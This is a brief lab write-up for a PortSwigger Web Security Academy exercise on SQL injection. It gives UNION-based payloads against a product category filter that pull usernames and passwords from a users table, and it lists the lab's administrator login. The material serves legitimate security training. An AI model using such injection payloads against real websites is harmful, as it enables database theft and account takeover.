---
title: 'Lab: SQL injection UNION attack, retrieving data from other tables'
tags: [Portswigger Web Security Academy, Web, Write Up, Web Security, OWASP, SQL Injection, Database Security]

category: "Security Practice｜Portswigger Web Security Academy｜SQL"
date: 2023-04-25
---

# Lab: SQL injection UNION attack, retrieving data from other tables
<!-- more -->
###### tags: `Portswigger Web Security Academy` `Web`
* Description: This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables. To construct such an attack, you need to combine some of the techniques you learned in previous labs.
* Hint:  The database contains a different table called users, with columns called username and password.

To solve the lab, perform a SQL injection UNION attack that retrieves all usernames and passwords, and use the information to log in as the administrator user. 

#### Exp
1. Using all technique we learned before
    
    According to union-based technique we learned before, we can consider there're 2 columns in this database and both of them are text strings
    
    Payload: `?category=Lifestyle' UNION SELECT 'Title name','Post content'--`
2. Find the detailed info in `users` table
    
    Payload: `?category=Lifestyle' UNION SELECT username, password FROM users--`
3. Login as administrator
    * Username: `administrator`
    * Password: `5kg73b7jinl9plif82d3`

![](https://i.imgur.com/kiRM6bX.png)